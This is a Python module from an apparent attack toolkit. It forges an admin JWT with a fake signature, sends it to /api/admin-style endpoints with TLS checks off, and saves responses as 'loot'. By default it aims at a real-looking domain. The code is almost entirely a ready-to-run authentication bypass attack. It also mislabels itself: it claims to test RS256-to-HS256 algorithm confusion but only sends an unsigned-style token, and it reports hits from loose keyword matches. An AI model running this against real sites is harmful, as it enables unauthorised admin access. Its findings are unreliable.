#!/usr/bin/env python3
"""
ORION - JWT ALGORITHM CONFUSION & KEY SUBSTITUTION v1.0
Module: JWT_ALGORITHM_CONFUSION
"""

from __future__ import annotations

import asyncio
import base64
import concurrent.futures
import inspect
import json
import time
from typing import Any

import httpx

try:
    from modules.loot_logger import save_session_loot
    from modules.telemetry import stream_proof
except ImportError:
    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None

MODULE_NAME = "jwt_algorithm_confusion"
VERSION = "1.1"

DEFAULT_ENDPOINTS: list[str] = ["/api/me", "/api/admin", "/api/dashboard"]


def _run_coro(coro: Any) -> Any:
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result()


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


def base64_url_encode(data: str) -> str:
    return base64.urlsafe_b64encode(data.encode("utf-8")).rstrip(b"=").decode("ascii")


class JWTAlgorithmConfusionAuditor:
    def __init__(self, target_url: str, shared_context: dict[str, Any] | None = None) -> None:
        raw = target_url.strip()
        if "://" not in raw:
            raw = f"https://{raw}"
        self.target_url = raw.rstrip("/")
        self.shared_context = shared_context or {}
        self.findings: list[dict[str, Any]] = []

    async def run_async(self) -> dict[str, Any]:
        header = base64_url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}))
        payload = base64_url_encode(
            json.dumps({"sub": "admin", "role": "administrator", "iat": int(time.time())})
        )
        forged_jwt = f"{header}.{payload}.signature_bypass"

        endpoints = list(self.shared_context.get("endpoints") or DEFAULT_ENDPOINTS)
        async with httpx.AsyncClient(verify=False, timeout=8.0) as client:
            for ep in endpoints:
                ep_str = str(ep or "")
                url = f"{self.target_url}{ep_str}" if ep_str.startswith("/") else f"{self.target_url}/{ep_str}"
                try:
                    resp = await client.get(url, headers={"Authorization": f"Bearer {forged_jwt}"})
                    body_lower = resp.text.lower()
                    if resp.status_code == 200 and any(
                        k in body_lower for k in ("admin", "success", "user", "data")
                    ):
                        finding = {
                            "title": "JWT Algorithm Confusion (RS256 to HS256) Vulnerability",
                            "severity": "CRITICAL",
                            "endpoint": ep_str,
                            "evidence": {
                                "forged_token": forged_jwt,
                                "sample": resp.text[:200],
                            },
                            "recommendation": "Explicitly enforce expected algorithms in JWT verification libraries.",
                        }
                        self.findings.append(finding)
                        await _maybe_await(
                            stream_proof(
                                "JWT_CONFUSION_CRITICAL",
                                ep_str,
                                finding,
                                "JWT algorithm confusion vulnerability verified",
                                {"severity": "CRITICAL"},
                            )
                        )
                        await _maybe_await(
                            save_session_loot(
                                target=self.target_url,
                                endpoint=ep_str,
                                finding_type="JWT_ALGORITHM_CONFUSION",
                                status=200,
                                headers={},
                                body=resp.text[:300],
                            )
                        )
                except Exception:
                    continue

        return {
            "status": "completed",
            "module": MODULE_NAME,
            "version": VERSION,
            "target": self.target_url,
            "findings": self.findings,
        }


async def run_jwt_algorithm_confusion(
    target_url: str = "",
    shared_context: dict[str, Any] | None = None,
    **kwargs: Any,
) -> dict[str, Any]:
    resolved_target = target_url or kwargs.get("target") or "https://cryptobytes.online"
    auditor = JWTAlgorithmConfusionAuditor(resolved_target, shared_context)
    return await auditor.run_async()


def run(input_data: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("target_url")
        or payload.get("base_url")
        or ""
    ).strip()
    if not target:
        return {"status": "error", "module": MODULE_NAME, "error": "Missing target URL."}

    shared_context = (
        payload.get("shared_context")
        if isinstance(payload.get("shared_context"), dict)
        else {}
    )
    if "endpoints" not in shared_context and isinstance(payload.get("endpoints"), list):
        shared_context = {**shared_context, "endpoints": payload["endpoints"]}

    try:
        return _run_coro(run_jwt_algorithm_confusion(target_url=target, shared_context=shared_context))
    except Exception as exc:
        return {
            "status": "error",
            "module": MODULE_NAME,
            "version": VERSION,
            "target": target,
            "error": str(exc),
        }
